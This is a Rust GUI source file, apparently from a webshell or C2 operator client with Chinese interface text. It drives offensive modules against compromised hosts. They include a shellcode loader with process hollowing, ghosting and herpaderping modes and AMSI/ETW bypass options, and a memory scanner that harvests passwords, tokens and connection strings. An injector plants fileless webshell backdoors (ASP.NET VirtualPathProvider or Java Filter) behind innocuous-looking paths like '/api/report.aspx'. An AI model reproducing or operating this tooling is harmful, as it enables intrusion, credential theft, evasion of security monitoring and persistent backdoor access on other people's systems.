                                    .range(0..=u32::MAX)
                                    .speed(1.0),
                            );
                        });
                    }
                });
            }
            Frame::NONE
                .inner_margin(Margin::symmetric(10, 8))
                .show(ui, |ui| {
                    let avail_h = ui.available_height().max(280.0);
                    let editor_h = ((avail_h - 8.0) * 0.46).max(130.0);
                    let console_h = (avail_h - editor_h - 8.0).max(140.0);
                    {
                        let st = state
                            .workbench_store
                            .get_or_default::<ShellcodeState>(shell_id);
                        let mut payload = std::mem::take(&mut st.payload_text);
                        let badge = payload_text_badge(&payload);
                        let badge_ref = badge.as_ref().map(|(text, tone)| (text.as_str(), *tone));
                        let mut clear_clicked = false;
                        let mut open_clicked = false;
                        render_code_editor_panel(
                            ui,
                            &palette,
                            &format!("sc_payload_{shell_id}"),
                            "shellcodeHex",
                            badge_ref,
                            editor_h,
                            &mut payload,
                            "在此粘贴 Shellcode Hex / Base64（也可点击右上角“打开文件”加载 raw / PE / .NET）",
                            |ui| {
                                if ghost_button(ui, &palette, "清空", false).clicked() {
                                    clear_clicked = true;
                                }
                                if ghost_button(ui, &palette, "打开文件", false).clicked() {
                                    open_clicked = true;
                                }
                            },
                        );
                        let mut new_error: Option<String> = None;
                        if clear_clicked {
                            payload.clear();
                        }
                        if open_clicked {
                            if let Some(p) = rfd::FileDialog::new()
                                .add_filter(
                                    "Shellcode / PE / .NET",
                                    &["bin", "exe", "dll", "sc", "raw", "dat", "txt"],
                                )
                                .pick_file()
                            {
                                match std::fs::read(&p) {
                                    Ok(bytes) => {
                                        payload = base64::engine::general_purpose::STANDARD
                                            .encode(&bytes);
                                    }
                                    Err(e) => new_error = Some(format!("读取文件失败: {e}")),
                                }
                            }
                        }
                        let st = state
                            .workbench_store
                            .get_or_default::<ShellcodeState>(shell_id);
                        st.payload_text = payload;
                        if let Some(e) = new_error {
                            st.error = Some(e);
                        }
                    }
                    ui.add_space(8.0);
                    render_shellcode_console(ui, &palette, state, shell_id, console_h);
                });
        }
    }

    if do_load {
        let st = state
            .workbench_store
            .get_or_default::<ShellcodeState>(shell_id);
        if st.pending.is_none() {
            st.error = None;
            st.last_meta = Some("shellcode · load".to_string());
            st.started_at = Some(Instant::now());
            st.pending = Some(backend.invoke_module(
                shell_id,
                "shellcode",
                build_module_params("info", json!({})),
            ));
        }
    }

    if run_sc {
        let st = state
            .workbench_store
            .get_or_default::<ShellcodeState>(shell_id);
        let (meta, module_name, method_name, built): (String, &str, String, Result<Value, String>) =
            match st.sub_tab.as_str() {
                "pe" => {
                    let path = st.pe_path.trim().to_string();
                    let pe_args = st.pe_args.trim();
                    let exec_mode = st.pe_exec_mode.trim().to_ascii_lowercase();
                    let host_path = st.excute_file.trim().to_string();
                    let meta = format!(
                        "MemoryPE · {} · {}",
                        file_display_name(&path),
                        if exec_mode.is_empty() {
                            "spawn"
                        } else {
                            exec_mode.as_str()
                        }
                    );
                    if matches!(
                        exec_mode.as_str(),
                        "ghost" | "herpaderp" | "hollow" | "inline" | "scrunner"
                    ) {
                        let host_default = match exec_mode.as_str() {
                            "ghost" | "herpaderp" => {
                                r"C:\Program Files\MySQL\MySQL Server 8.0\mysqld.exe".to_string()
                            }
                            _ => r"C:\Windows\System32\notepad.exe".to_string(),
                        };
                        let fake_path = if host_path.is_empty()
                            || host_path.eq_ignore_ascii_case(DEFAULT_SHELLCODE_SPAWN_FILE)
                        {
                            host_default
                        } else {
                            host_path
                        };
                        let out: Result<Value, String> = (|| {
                            let pe_bytes = std::fs::read(&path)
                                .map_err(|e| format!("读取 PE 文件失败: {e}"))?;
                            let b64_eng = base64::engine::general_purpose::STANDARD;
                            let timeout = st.pe_read_wait_ms.max(1000);
                            match exec_mode.as_str() {
                                "inline" => {
                                    let (sc, convert_log) =
                                        ws_core::pe_to_shellcode::convert_pe(&pe_bytes, &[])?;
                                    let mut obj = serde_json::Map::new();
                                    obj.insert("data".into(), Value::String(b64_eng.encode(&sc)));
                                    obj.insert(
                                        "method".into(),
                                        Value::String(st.pe_inline_method.clone()),
                                    );
                                    obj.insert("waitMs".into(), Value::from(st.pe_read_wait_ms));
                                    obj.insert(
                                        "convertLog".into(),
                                        Value::String(convert_log.join("\n")),
                                    );
                                    Ok(Value::Object(obj))
                                }
                                "scrunner" => {
                                    let (sc, convert_log) =
                                        ws_core::pe_to_shellcode::convert_pe(&pe_bytes, &[])?;
                                    let mut obj = serde_json::Map::new();
                                    obj.insert("data".into(), Value::String(b64_eng.encode(&sc)));
                                    obj.insert("fakePath".into(), Value::String(fake_path));
                                    if !pe_args.is_empty() {
                                        obj.insert(
                                            "startupArgs".into(),
                                            Value::String(pe_args.to_string()),
                                        );
                                    }
                                    obj.insert("wait".into(), Value::Bool(true));
                                    obj.insert("captureOutput".into(), Value::Bool(true));
                                    obj.insert("timeout".into(), Value::from(timeout));
                                    obj.insert(
                                        "convertLog".into(),
                                        Value::String(convert_log.join("\n")),
                                    );
                                    Ok(Value::Object(obj))
                                }
                                _ => {
                                    let mut obj = serde_json::Map::new();
                                    obj.insert(
                                        "data".into(),
                                        Value::String(b64_eng.encode(&pe_bytes)),
                                    );
                                    obj.insert("fakePath".into(), Value::String(fake_path));
                                    if !pe_args.is_empty() {
                                        obj.insert(
                                            "startupArgs".into(),
                                            Value::String(pe_args.to_string()),
                                        );
                                    }
                                    obj.insert("wait".into(), Value::Bool(true));
                                    obj.insert("captureOutput".into(), Value::Bool(true));
                                    obj.insert("timeout".into(), Value::from(timeout));
                                    Ok(Value::Object(obj))
                                }
                            }
                        })();
                        let method = match exec_mode.as_str() {
                            "ghost" | "herpaderp" | "hollow" | "inline" | "scrunner" => {
                                exec_mode.clone()
                            }
                            _ => "run".to_string(),
                        };
                        (meta, "process_inject", method, out)
                    } else {
                        let spawn_line = if pe_args.is_empty() {
                            st.excute_file.trim().to_string()
                        } else {
                            format!("{} {}", st.excute_file.trim(), pe_args)
                        };
                        let opts = ShellcodeConvertOptions {
                            input_kind: "pe",
                            command_line: "",
                            is64: true,
                            bypass_amsi: true,
                            bypass_etw: false,
                        };
                        (
                            meta,
                            "shellcode",
                            "run".to_string(),
                            build_shellcode_launch_args(
                                "spawn",
                                "",
                                &path,
                                &spawn_line,
                                0,
                                st.pe_read_wait_ms,
                                false,
                                &opts,
                            ),
                        )
                    }
                }
                "assembly" => {
                    let path = st.assembly_path.trim().to_string();
                    let opts = ShellcodeConvertOptions {
                        input_kind: "dotnet",
                        command_line: &st.assembly_args,
                        is64: st.is64,
                        bypass_amsi: st.bypass_amsi,
                        bypass_etw: st.bypass_etw,
                    };
                    (
                        format!("ExecuteAssembly · {}", file_display_name(&path)),
                        "shellcode",
                        "run".to_string(),
                        build_shellcode_launch_args(
                            "spawn",
                            "",
                            &path,
                            &st.excute_file,
                            0,
                            st.assembly_read_wait_ms,
                            false,
                            &opts,
                        ),
                    )
                }
                _ => {
                    let opts = ShellcodeConvertOptions::default();
                    (
                        format!("shellcode · {}", st.mode),
                        "shellcode",
                        "run".to_string(),
                        build_shellcode_launch_args(
                            &st.mode,
                            &st.payload_text,
                            "",
                            &st.excute_file,
                            st.pid,
                            st.read_wait_ms,
                            st.terminate,
                            &opts,
                        ),
                    )
                }
            };
        match built {
            Ok(args) => {
                st.error = None;
                st.last_meta = Some(meta);
                st.started_at = Some(Instant::now());
                st.pending = Some(backend.invoke_module(
                    shell_id,
                    module_name,
                    build_module_params(&method_name, args),
                ));
            }
            Err(e) => st.error = Some(e),
        }
    }
}

fn render_shellcode_console(
    ui: &mut Ui,
    palette: &Palette,
    state: &mut DesktopAppState,
    shell_id: &str,
    height: f32,
) {
    let (loading, tid, elapsed, meta, mut console, mut raw, mut show_raw, mut err) = {
        let st = state
            .workbench_store
            .get_or_default::<ShellcodeState>(shell_id);
        (
            st.pending.is_some(),
            st.last_task_id.clone(),
            st.last_elapsed_ms,
            st.last_meta.clone(),
            std::mem::take(&mut st.console),
            std::mem::take(&mut st.output),
            st.show_raw,
            st.error.take(),
        )
    };
    render_console_pane(
        ui,
        palette,
        state,
        &format!("sc_out_{shell_id}"),
        loading,
        tid.as_deref(),
        elapsed,
        meta.as_deref(),
        height,
        &mut console,
        &mut raw,
        &mut show_raw,
        &mut err,
    );
    let st = state
        .workbench_store
        .get_or_default::<ShellcodeState>(shell_id);
    st.console = console;
    st.output = raw;
    st.show_raw = show_raw;
    st.error = err;
}

// ---------------------------------------------------------------------------
// 3. MemorySpiderTab
// ---------------------------------------------------------------------------

struct MemorySpiderState {
    scope: String,
    pattern: String,
    output: String,
    console: String,
    show_raw: bool,
    last_task_id: Option<String>,
    last_elapsed_ms: Option<u64>,
    last_meta: Option<String>,
    error: Option<String>,
    started_at: Option<Instant>,
    pending: Option<PendingResult<Value>>,
}

impl Default for MemorySpiderState {
    fn default() -> Self {
        Self {
            scope: "all".to_string(),
            pattern: String::new(),
            output: String::new(),
            console: String::new(),
            show_raw: false,
            last_task_id: None,
            last_elapsed_ms: None,
            last_meta: None,
            error: None,
            started_at: None,
            pending: None,
        }
    }
}

fn memory_spider_mode_label(scope: &str, is_dotnet: bool) -> &'static str {
    if scope == "heap" {
        if is_dotnet {
            "深度扫描 (全内存)"
        } else {
            "深度扫描"
        }
    } else {
        "快速扫描"
    }
}

fn memory_spider_mode_desc(scope: &str, is_dotnet: bool) -> &'static str {
    if is_dotnet {
        if scope == "heap" {
            "深度扫描（全内存）：遍历当前 .NET 进程可读内存中的 ASCII / UTF-16 字符串，匹配口令、连接串、密钥、令牌（限时约 12 秒）。"
        } else {
            "快速扫描：读取环境变量、web.config/app.config、进程命令行、已加载程序集和当前进程内存中的口令/连接串/令牌（限时约 3.5 秒）。"
        }
    } else if scope == "heap" {
        "深度扫描：触发 hprof 堆转储并在堆中搜索敏感字符串，覆盖更全但会占用较多内存/时间（大堆可能数分钟）。"
    } else {
        "快速扫描：读取当前 JVM 内存中的 Spring / Druid / Hikari / WebLogic / Shiro / OSS 等配置对象、字段名口令及环境变量，通常秒级完成。"
    }
}

pub fn render_memory_spider(ui: &mut Ui, shell_id: &str, state: &mut DesktopAppState) {
    let palette = state.palette();
    let backend = state.backend.clone();
    let _ = take_tab_refresh(state, shell_id, WorkbenchTab::MemorySpider);
    let runtime_lower = state
        .find_shell(shell_id)
        .map(|s| format!("{:?}", s.runtime).to_ascii_lowercase())
        .unwrap_or_default();
    let is_dotnet = runtime_lower.contains("dotnet")
        || runtime_lower.contains("net_framework")
        || runtime_lower.contains("netframework")
        || runtime_lower.contains("csharp")
        || runtime_lower.contains("aspx");

    let mut do_run = false;
    let mut do_cancel = false;
    let mut toast_err: Option<String> = None;
    let mut online_ms: Option<u64> = None;
    let mut mark_online = false;

    {
        let st = state
            .workbench_store
            .get_or_default::<MemorySpiderState>(shell_id);
        if let Some(res) = PendingResult::poll_slot(&mut st.pending) {
            let ms = st
                .started_at
                .take()
                .map(|t| (t.elapsed().as_millis() as u64).max(1));
            st.last_elapsed_ms = ms;
            match res {
                Ok(v) => {
                    mark_online = true;
                    if ms.is_some() {
                        online_ms = ms;
                    }
                    st.error = None;
                    st.last_task_id = extract_task_id(&v);
                    st.output = pretty_json(&v);
                    st.console = format_console_result("memoryspider", &v);
                    st.show_raw = false;
                }
                Err(e) => {
                    let msg = format!("内存凭据扫描失败: {e}");
                    st.error = Some(msg.clone());
                    toast_err = Some(msg);
                }
            }
        }
    }

    if mark_online {
        state.mark_shell_online(shell_id, None, online_ms);
    }

    if let Some(err) = toast_err {
        state.toast_error(err.clone());
        state.push_log(LogLevel::Error, format!("[{shell_id}] {err}"));
    }

    let loading_now = state
        .workbench_store
        .get_or_default::<MemorySpiderState>(shell_id)
        .pending
        .is_some();
    if !loading_now && ui.input_mut(|i| i.consume_key(Modifiers::COMMAND, Key::Enter)) {
        do_run = true;
    }

    workbench_toolbar(ui, &palette, |ui| {
        let st = state
            .workbench_store
            .get_or_default::<MemorySpiderState>(shell_id);
        let loading = st.pending.is_some();
        ui.horizontal(|ui| {
            ui.label(
                RichText::new("memoryspider · 内存凭据扫描")
                    .monospace()
                    .size(metrics::FONT_SM)
                    .color(palette.text_primary),
            );
            status_badge(
                ui,
                &palette,
                memory_spider_mode_label(&st.scope, is_dotnet),
                BadgeTone::Info,
            );
            ui.with_layout(Layout::right_to_left(Align::Center), |ui| {
                if ui
                    .add_enabled_ui(!loading, |ui| {
                        primary_button(ui, &palette, "开始扫描 (Ctrl+Enter)")
                    })
                    .inner
                    .clicked()
                {
                    do_run = true;
                }
                if loading {
                    if secondary_button(ui, &palette, "取消").clicked() {
                        do_cancel = true;
                    }
                    ui.spinner();
                }
            });
        });
    });

    if do_cancel {
        let st = state
            .workbench_store
            .get_or_default::<MemorySpiderState>(shell_id);
        st.pending = None;
        st.started_at = None;
        state.toast_info("已取消等待当前扫描请求");
    }

    ui.spacing_mut().item_spacing = Vec2::ZERO;
    {
        let st = state
            .workbench_store
            .get_or_default::<MemorySpiderState>(shell_id);
        let mut desc = String::new();
        plugin_form_strip(ui, &palette, |ui| {
            ui.horizontal_wrapped(|ui| {
                form_label(ui, &palette, "扫描模式:");
                if ghost_button(ui, &palette, "快速扫描", st.scope == "all").clicked() {
                    st.scope = "all".to_string();
                }
                let deep_label = if is_dotnet {
                    "深度扫描 (全内存)"
                } else {
                    "深度扫描 (堆转储)"
                };
                if ghost_button(ui, &palette, deep_label, st.scope == "heap").clicked() {
                    st.scope = "heap".to_string();
                }
                form_label(ui, &palette, "关键字/正则:");
                form_input(
                    ui,
                    &mut st.pattern,
                    380.0,
                    "可选；逗号分隔关键字，如 password,secret,jdbc；留空使用内置规则",
                );
            });
            desc = memory_spider_mode_desc(&st.scope, is_dotnet).to_string();
            ui.label(
                RichText::new(desc.as_str())
                    .size(metrics::FONT_XS)
                    .color(palette.text_muted),
            );
        });
    }

    Frame::NONE
        .inner_margin(Margin::symmetric(10, 8))
        .show(ui, |ui| {
            let console_h = ui.available_height().max(240.0);
            let (loading, tid, elapsed, meta, mut console, mut raw, mut show_raw, mut err) = {
                let st = state
                    .workbench_store
                    .get_or_default::<MemorySpiderState>(shell_id);
                (
                    st.pending.is_some(),
                    st.last_task_id.clone(),
                    st.last_elapsed_ms,
                    st.last_meta.clone(),
                    std::mem::take(&mut st.console),
                    std::mem::take(&mut st.output),
                    st.show_raw,
                    st.error.take(),
                )
            };
            render_console_pane(
                ui,
                &palette,
                state,
                &format!("ms_out_{shell_id}"),
                loading,
                tid.as_deref(),
                elapsed,
                meta.as_deref(),
                console_h,
                &mut console,
                &mut raw,
                &mut show_raw,
                &mut err,
            );
            let st = state
                .workbench_store
                .get_or_default::<MemorySpiderState>(shell_id);
            st.console = console;
            st.output = raw;
            st.show_raw = show_raw;
            st.error = err;
        });

    if do_run {
        let st = state
            .workbench_store
            .get_or_default::<MemorySpiderState>(shell_id);
        if st.pending.is_none() {
            let mut args = serde_json::Map::new();
            args.insert("scope".into(), Value::String(st.scope.clone()));
            if !st.pattern.trim().is_empty() {
                args.insert(
                    "keywords".into(),
                    Value::String(st.pattern.trim().to_string()),
                );
            }
            st.error = None;
            st.last_meta = Some(format!(
                "memoryspider · {}",
                memory_spider_mode_label(&st.scope, is_dotnet)
            ));
            st.started_at = Some(Instant::now());
            st.pending = Some(backend.invoke_module(
                shell_id,
                "memoryspider",
                build_module_params("scan", Value::Object(args)),
            ));
        }
    }
}

// ---------------------------------------------------------------------------
// 4. MemshellInjectorTab
// ---------------------------------------------------------------------------

struct MemshellInjectorState {
    mode: String,
    inject_kind: String,
    ghost_contents: String,
    url_pattern: String,
    filter_name: String,
    c2_profile: String,
    password: String,
    secret_key: String,
    header_name: String,
    confirming_remove: bool,
    output: String,
    console: String,
    show_raw: bool,
    last_task_id: Option<String>,
    last_elapsed_ms: Option<u64>,
    last_meta: Option<String>,
    error: Option<String>,
    started_at: Option<Instant>,
    pending: Option<PendingResult<Value>>,
}

impl Default for MemshellInjectorState {
    fn default() -> Self {
        Self {
            mode: "profile".to_string(),
            inject_kind: "vpp".to_string(),
            ghost_contents: String::new(),
            url_pattern: "/api/report.aspx".to_string(),
            filter_name: "wsnext_ms".to_string(),
            c2_profile: String::new(),
            password: "pass".to_string(),
            secret_key: String::new(),
            header_name: "X-Report-Token".to_string(),
            confirming_remove: false,
            output: String::new(),
            console: String::new(),
            show_raw: false,
            last_task_id: None,
            last_elapsed_ms: None,
            last_meta: None,
            error: None,
            started_at: None,
            pending: None,
        }
    }
}

pub fn render_memshell_injector(ui: &mut Ui, shell_id: &str, state: &mut DesktopAppState) {
    let palette = state.palette();
    let backend = state.backend.clone();
    let _ = take_tab_refresh(state, shell_id, WorkbenchTab::MemshellInjector);
    let runtime_lower = state
        .find_shell(shell_id)
        .map(|s| format!("{:?}", s.runtime).to_ascii_lowercase())
        .unwrap_or_default();
    let is_dotnet = runtime_lower.contains("dotnet")
        || runtime_lower.contains("net_framework")
        || runtime_lower.contains("netframework")
        || runtime_lower.contains("csharp")
        || runtime_lower.contains("aspx");
    if is_dotnet {
        let st = state
            .workbench_store
            .get_or_default::<MemshellInjectorState>(shell_id);
        if st
            .url_pattern
            .trim()
            .eq_ignore_ascii_case("/api/report.aspx")
        {
            st.url_pattern = "/api/report.aspx".to_string();
        }
    }

    let mut do_inject = false;
    let mut do_remove = false;
    let mut do_list = false;
    let mut do_cancel = false;
    let mut toast_err: Option<String> = None;
    let mut online_ms: Option<u64> = None;
    let mut mark_online = false;

    {
        let st = state
            .workbench_store
            .get_or_default::<MemshellInjectorState>(shell_id);
        if let Some(res) = PendingResult::poll_slot(&mut st.pending) {
            let ms = st
                .started_at
                .take()
                .map(|t| (t.elapsed().as_millis() as u64).max(1));
            st.last_elapsed_ms = ms;
            match res {
                Ok(v) => {
                    mark_online = true;
                    if ms.is_some() {
                        online_ms = ms;
                    }
                    st.error = None;
                    st.last_task_id = extract_task_id(&v);
                    st.output = pretty_json(&v);
                    st.console = format_console_result("memshell", &v);
                    st.show_raw = false;
                }
                Err(e) => {
                    let msg = format!("内存马操作失败: {e}");
                    st.error = Some(msg.clone());
                    toast_err = Some(msg);
                }
            }
        }
    }

    if mark_online {
        state.mark_shell_online(shell_id, None, online_ms);
    }

    if let Some(err) = toast_err {
        state.toast_error(err.clone());
        state.push_log(LogLevel::Error, format!("[{shell_id}] {err}"));
    }

    let (loading_now, confirming_now) = {
        let st = state
            .workbench_store
            .get_or_default::<MemshellInjectorState>(shell_id);
        (st.pending.is_some(), st.confirming_remove)
    };
    if confirming_now && ui.input_mut(|i| i.consume_key(Modifiers::NONE, Key::Escape)) {
        state
            .workbench_store
            .get_or_default::<MemshellInjectorState>(shell_id)
            .confirming_remove = false;
    } else if !loading_now
        && !confirming_now
        && ui.input_mut(|i| i.consume_key(Modifiers::COMMAND, Key::Enter))
    {
        do_inject = true;
    }

    workbench_toolbar(ui, &palette, |ui| {
        let st = state
            .workbench_store
            .get_or_default::<MemshellInjectorState>(shell_id);
        let loading = st.pending.is_some();
        ui.horizontal(|ui| {
            if ui
                .add_enabled_ui(!loading, |ui| secondary_button(ui, &palette, "列出"))
                .inner
                .clicked()
            {
                st.confirming_remove = false;
                do_list = true;
            }
            if ui
                .add_enabled_ui(!loading, |ui| danger_button(ui, &palette, "卸载"))
                .inner
                .clicked()
            {
                st.confirming_remove = true;
            }
            ui.with_layout(Layout::right_to_left(Align::Center), |ui| {
                if ui
                    .add_enabled_ui(!loading, |ui| {
                        primary_button(ui, &palette, "注入内存马")
                            .on_hover_text("执行部署操作 (Ctrl+Enter)")
                    })
                    .inner
                    .clicked()
                {
                    st.confirming_remove = false;
                    do_inject = true;
                }
                if loading {
                    if secondary_button(ui, &palette, "取消").clicked() {
                        do_cancel = true;
                    }
                    ui.spinner();
                }
            });
        });
    });

    if do_cancel {
        let st = state
            .workbench_store
            .get_or_default::<MemshellInjectorState>(shell_id);
        st.pending = None;
        st.started_at = None;
        state.toast_info("已取消等待当前请求");
    }

    // Inline uninstall confirmation bar (TOOLBAR_H=30, danger_soft fill, L3 danger_primary_button).
    {
        let st = state
            .workbench_store
            .get_or_default::<MemshellInjectorState>(shell_id);
        if st.confirming_remove && st.pending.is_none() {
            let target_name = if is_dotnet {
                if st.url_pattern.trim().is_empty() {
                    "/api/report.aspx".to_string()
                } else {
                    st.url_pattern.trim().to_string()
                }
            } else if st.filter_name.trim().is_empty() {
                "默认 Filter".to_string()
            } else {
                st.filter_name.trim().to_string()
            };
            let bar_resp = Frame::NONE
                .fill(palette.danger_soft)
                .inner_margin(Margin::symmetric(8, 3))
                .show(ui, |ui| {
                    let avail_w = ui.available_width();
                    if avail_w.is_finite() && avail_w > 0.0 {
                        ui.set_min_width(avail_w);
                    }
                    ui.set_min_height((metrics::TOOLBAR_H - 6.0).max(metrics::CONTROL_H));
                    ui.spacing_mut().item_spacing = Vec2::new(6.0, 0.0);
                    ui.horizontal(|ui| {
                        paint_icon(ui, IconKind::Alert, 13.0, palette.danger);
                        ui.label(
                            RichText::new(format!(
                                "确认卸载{}「{target_name}」？按 Esc 可取消。",
                                if is_dotnet { "内存马" } else { " Filter" }
                            ))
                            .font(semibold_font_for(ui, metrics::FONT_SM))
                            .color(palette.danger),
                        );
                        ui.with_layout(Layout::right_to_left(Align::Center), |ui| {
                            if danger_primary_button(ui, &palette, "确认卸载").clicked() {
                                st.confirming_remove = false;
                                do_remove = true;
                            }
                            if secondary_button(ui, &palette, "取消").clicked() {
                                st.confirming_remove = false;
                            }
                        });
                    });
                });
            let r = bar_resp.response.rect;
            ui.painter().line_segment(
                [
                    egui::pos2(r.left(), r.bottom()),
                    egui::pos2(r.right(), r.bottom()),
                ],
                Stroke::new(metrics::STROKE_UI, palette.danger.linear_multiply(0.5)),
            );
        }
    }

    ui.spacing_mut().item_spacing = Vec2::ZERO;
    let shell_c2_profile = state
        .find_shell(shell_id)
        .map(|s| s.c2_profile.trim().to_string())
        .unwrap_or_default();
    let mut profile_options: Vec<String> = state.c2_profiles.clone();
    for sample in state.backend.sample_c2_profiles() {
        if !profile_options.iter().any(|n| n == &sample.name) {
            profile_options.push(sample.name);
        }
    }
    if is_dotnet {
        let st = state
            .workbench_store
            .get_or_default::<MemshellInjectorState>(shell_id);
        let mut load_ghost_file = false;
        plugin_form_strip(ui, &palette, |ui| {
            ui.horizontal_wrapped(|ui| {
                form_label(ui, &palette, "注入类型:");
                if ghost_button(ui, &palette, "VPP 内存马 (WSNP)", st.inject_kind == "vpp")
                    .clicked()
                {
                    st.inject_kind = "vpp".to_string();
                }
                if ghost_button(
                    ui,
                    &palette,
                    "GhostWebshell 虚拟页面",
                    st.inject_kind == "ghost",
                )
                .clicked()
                {
                    st.inject_kind = "ghost".to_string();
                }
                form_label(ui, &palette, "路由路径:");
                form_input(ui, &mut st.url_pattern, 150.0, "/api/report.aspx");
            });
            if st.inject_kind == "ghost" {
                ui.horizontal_wrapped(|ui| {
                    form_label(ui, &palette, "页面内容:");
                    if secondary_button(ui, &palette, "从本地文件载入").clicked() {
                        load_ghost_file = true;
                    }
                    status_badge(
                        ui,
                        &palette,
                        &format!("{} 字节", st.ghost_contents.len()),
                        BadgeTone::Neutral,
                    );
                });
                ui.add(
                    egui::TextEdit::multiline(&mut st.ghost_contents)
                        .font(egui::TextStyle::Monospace)
                        .desired_rows(6)
                        .desired_width(f32::INFINITY)
                        .hint_text(
                            "贴入要在该虚拟路径返回的内容，如 ASPX / ASHX / HTML / 文本页面",
                        ),
                );
                ui.label(
                    RichText::new(
                        "说明: GhostWebshell 通过 ASP.NET VirtualPathProvider 在指定虚拟路径直接返回自定义页面内容，不走 WSNP 协议；可托管任意 aspx/ashx/html（如独立后门页、诱饵页或自写脚本）。路径带 .aspx/.ashx 扩展名时由 ASP.NET 编译执行；列表/卸载用于管理已注册的虚拟页面。",
                    )
                    .size(metrics::FONT_XS)
                    .color(palette.text_muted),
                );
            } else {
                ui.horizontal_wrapped(|ui| {
                    form_label(ui, &palette, "连接密码:");
                    form_input(ui, &mut st.password, 130.0, "留空则不校验请求头");
                    form_label(ui, &palette, "请求头:");
                    form_input(ui, &mut st.header_name, 140.0, "X-Report-Token");
                    form_label(ui, &palette, "通信密钥:");
                    form_input(ui, &mut st.secret_key, 140.0, "留空则请求体不加密");
                });
                ui.label(
                    RichText::new(
                        "说明: .NET 内存马通过 ASP.NET VirtualPathProvider 注册，向“路由路径”POST WSNP v1 JSON（请求头 <请求头名称>: <连接密码>，请求体可用通信密钥 XOR）。路由路径需带 ASP.NET 扩展名（如 .aspx，未带扩展名会自动补 .aspx）。注入后可把目标 URL 指向该路径并用当前目标的通信密钥/连接方式访问；“列出/卸载”用于管理已注册的 VirtualPathProvider。",
                    )
                    .size(metrics::FONT_XS)
                    .color(palette.text_muted),
                );
            }
        });
        if load_ghost_file {
            if let Some(p) = rfd::FileDialog::new()
                .add_filter("Web Page", &["aspx", "ashx", "asp", "html", "htm", "txt"])
                .pick_file()
            {
                match std::fs::read_to_string(&p) {
                    Ok(text) => st.ghost_contents = text,
                    Err(e) => st.error = Some(format!("读取页面文件失败: {e}")),
                }
            }
        }
    } else {
        let st = state
            .workbench_store
            .get_or_default::<MemshellInjectorState>(shell_id);
        if st.c2_profile.is_empty() || !profile_options.contains(&st.c2_profile) {
            st.c2_profile =
                if !shell_c2_profile.is_empty() && profile_options.contains(&shell_c2_profile) {
                    shell_c2_profile.clone()
                } else {
                    profile_options.first().cloned().unwrap_or_default()
                };
        }
        plugin_form_strip(ui, &palette, |ui| {
            ui.horizontal_wrapped(|ui| {
                form_label(ui, &palette, "注入类型:");
                if ghost_button(ui, &palette, "流量模板内存马 (推荐)", st.mode == "profile")
                    .clicked()
                {
                    st.mode = "profile".to_string();
                }
                if ghost_button(ui, &palette, "内置 JSON 内存马", st.mode == "json").clicked()
                {
                    st.mode = "json".to_string();
                }
            });
            ui.horizontal_wrapped(|ui| {
                form_label(ui, &palette, "路由路径:");
                form_input(ui, &mut st.url_pattern, 150.0, "/api/report.aspx");
                form_label(ui, &palette, "Filter 名称:");
                form_input(ui, &mut st.filter_name, 140.0, "wsnext_ms");
                if st.mode == "profile" {
                    form_label(ui, &palette, "流量模板:");
                    let selected_label = if st.c2_profile.is_empty() {
                        "(无可用流量模板)"
                    } else {
                        st.c2_profile.as_str()
                    };
                    egui::ComboBox::from_id_salt(("memshell_c2_profile", shell_id))
                        .selected_text(selected_label)
                        .width(220.0)
                        .show_ui(ui, |ui| {
                            for name in &profile_options {
                                ui.selectable_value(
                                    &mut st.c2_profile,
                                    name.clone(),
                                    name.as_str(),
                                );
                            }
                        });
                    if !shell_c2_profile.is_empty() && st.c2_profile == shell_c2_profile {
                        status_badge(ui, &palette, "当前目标绑定", BadgeTone::Info);
                    }
                }
            });
            if st.mode == "profile" {
                ui.label(
                    RichText::new(
                        "说明: 可选择任意已保存或内置的流量模板(c2_profile)生成并注入内存马：请求载体、加密链、响应封装均按所选模板生成，认证密钥沿用当前目标。注入后用所选流量模板 + 当前目标的通信密钥/连接密码 + 访问路径新建目标即可作为新 Shell 连接（无需密码/请求头）。",
                    )
                    .size(metrics::FONT_XS)
                    .color(palette.text_muted),
                );
                if profile_options.is_empty() {
                    ui.label(
                        RichText::new(
                            "当前没有可用流量模板：请先在流量配置页保存模板，或改用“内置 JSON 内存马”。",
                        )
                        .size(metrics::FONT_XS)
                        .color(palette.warning),
                    );
                }
            } else {
                ui.horizontal_wrapped(|ui| {
                    form_label(ui, &palette, "连接密码:");
                    form_input(ui, &mut st.password, 150.0, "留空则不做请求头校验");
                    form_label(ui, &palette, "通信密钥:");
                    form_input(ui, &mut st.secret_key, 160.0, "留空则请求体不加密");
                    form_label(ui, &palette, "请求头:");
                    form_input(ui, &mut st.header_name, 150.0, "X-Report-Token");
                });
                ui.label(
                    RichText::new(
                        "说明: 内置 JSON 协议 Filter 内存马，请求头 <请求头名称>: <连接密码>，请求体 JSON（op=ping|exec，可选用通信密钥 XOR）。",
                    )
                    .size(metrics::FONT_XS)
                    .color(palette.text_muted),
                );
            }
        });
    }

    Frame::NONE
        .inner_margin(Margin::symmetric(10, 8))
        .show(ui, |ui| {
            let console_h = ui.available_height().max(240.0);
            let (loading, tid, elapsed, meta, mut console, mut raw, mut show_raw, mut err) = {
                let st = state
                    .workbench_store
                    .get_or_default::<MemshellInjectorState>(shell_id);
                (
                    st.pending.is_some(),
                    st.last_task_id.clone(),
                    st.last_elapsed_ms,
                    st.last_meta.clone(),
                    std::mem::take(&mut st.console),
                    std::mem::take(&mut st.output),
                    st.show_raw,
                    st.error.take(),
                )
            };
            render_console_pane(
                ui,
                &palette,
                state,
                &format!("ms_inj_out_{shell_id}"),
                loading,
                tid.as_deref(),
                elapsed,
                meta.as_deref(),
                console_h,
                &mut console,
                &mut raw,
                &mut show_raw,
                &mut err,
            );
            let st = state
                .workbench_store
                .get_or_default::<MemshellInjectorState>(shell_id);
            st.console = console;
            st.output = raw;
            st.show_raw = show_raw;
            st.error = err;
        });

    if do_list || do_inject || do_remove {
        let st = state
            .workbench_store
            .get_or_default::<MemshellInjectorState>(shell_id);
        if st.pending.is_none() {
            if is_dotnet {
                let ghost = st.inject_kind.eq_ignore_ascii_case("ghost");
                if ghost && do_inject && st.ghost_contents.trim().is_empty() {
                    st.error = Some(
                        "GhostWebshell 需要填写页面内容（可直接粘贴或从本地文件载入）".to_string(),
                    );
                } else {
                    let (method, mut args) = if do_list {
                        ("list", json!({}))
                    } else if do_remove {
                        ("remove", json!({}))
                    } else {
                        ("inject", json!({}))
                    };
                    if ghost {
                        if do_inject {
                            args["virtualPath"] = Value::String(st.url_pattern.trim().to_string());
                            args["contents"] = Value::String(st.ghost_contents.clone());
                            args["type"] = Value::String("aspx".to_string());
                        }
                        if do_remove {
